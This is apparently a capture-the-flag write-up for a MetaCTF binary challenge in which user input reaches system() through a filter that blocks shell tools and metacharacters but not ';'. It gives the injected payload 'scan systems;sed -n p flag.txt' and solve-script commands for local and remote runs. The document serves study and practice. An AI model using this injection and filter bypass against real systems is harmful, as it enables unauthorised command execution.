# Satellite Command

## Category
Binary Exploitation

## Summary
The binary implements a SATCOM prompt with a `scan [directory]` command. It
filters a list of dangerous substrings, then builds a shell command with
`snprintf("ls -l ./satellite/%s 2>/dev/null", user_input)` and executes it with
`system()`. The filter blocks strings such as `cat`, `sh`, `/`, `$`, pipes, and
redirection, but it does not block `;`, so command injection is still possible.

## Steps
1. Reverse `main()` and `is_blocked()`.
2. Confirm the sink:
   `system("ls -l ./satellite/%s 2>/dev/null")`.
3. Confirm the blocked terms include `cat`, `less`, `more`, `head`, `tail`,
   `bash`, `sh`, `python`, `perl`, `|`, `&&`, `||`, `>`, `<`, backtick, `$`,
   `/`, and `..`.
4. Inject a second command with `;` and use `sed`, which is not blocked:
   `scan systems;sed -n p flag.txt`.

## Reproduce
Local proof against the bundled fake flag:

```bash
python3 MetaCTF/satellite-command/solve.py
```

Remote usage:

```bash
python3 MetaCTF/satellite-command/solve.py --host HOST --port PORT
```

## Local Proof
```text
[DEBUG] Executing command: ls -l ./satellite/systems;sed -n p flag.txt 2>/dev/null
MetaCTF{Fake_Flag_For_Testing}
```

## Flag
The bundled local flag is `MetaCTF{Fake_Flag_For_Testing}`. Run the same exploit
against the deployed service to print the real flag.
